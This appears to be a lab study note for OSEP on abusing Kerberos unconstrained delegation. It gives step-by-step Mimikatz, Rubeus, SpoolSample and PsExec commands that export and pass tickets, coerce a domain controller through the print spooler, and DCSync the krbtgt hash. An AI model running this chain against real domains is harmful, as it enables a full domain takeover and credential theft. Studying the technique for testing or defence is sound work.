# Unconstrained Delegation

forwardable TGT solves the Kerberos double-hop issue

## Enumerate

To check which computer that is configured with unconstrained delegation

The information is stored in userAccountControl as TRUSTED\_FOR\_DELEGATION

```powershell
PS C:\> Get-DomainComputer -Unconstrained
```

## Get TGT ticket

We have to be on that computer and compromised the service account when unconstrained delegation is operating normally

To simulate it, we use elevated command prompt

```bash
mimikatz # privilege::debug
Privilege '20' OK

mimikatz # sekurlsa::tickets
```

<figure><img src="../.gitbook/assets/Screenshot 2024-08-22 at 2.22.51 PM.png" alt=""><figcaption></figcaption></figure>

If we find forwardable is under Ticket Granting Ticket

```bash
mimikatz # sekurlsa::tickets /export

mimikatz # kerberos::ptt [0;3e7]-2-1-40exxxxx-OSEP$@krbtgt-XDRLAB.LOCAL.kirbi

mimikatz # exit

C:\> C:\Users\jieliau\Downloads\SysInternalsSuite\PsExec.exe \\winad2019 cmd

Starting PSEXECSVC service on winad2019...
C:\Windows\system32\> whoami /user
USER INFORMATION
----------------

 User Name             SID
 ==================    ===================
 xdrlab\administrator  S-1-5-21-xxx-xxx-xxx-500
```

## Pretend Domain Controller

### Theory

We force SYSTEM account to authenticate via the MS-RPRN interface and use Rubeus to monitor the TGT ticket. Once we have the TGT ticket, we Pass The Ticket and get the krbtgt NTLM hash

### Steps

```bash
# To check the spooler service is running on WinAD2019
PS C:\> dir \\winad2019\pipe\spoolss

# Use Rubeus to monitor
C:\> Rubeus.exe monitor /interval:5 /filteruser:WINAD2019$

# Use SpoolSample to force Spooler service on WINAD2019 to auth back
C:\> SpoolSample.exe WINAD2019 OSEP2

# Pass The Ticket to the session - This is the TGT of the domain controler machine account
C:\> Rubeus ptt /ticket:doIF.....

# Use mimikatz to get krbtgt NTLM
mimikatz # lsadump::dcsync /domain:xdrlab.local /user:xdrlab\krbtgt
```
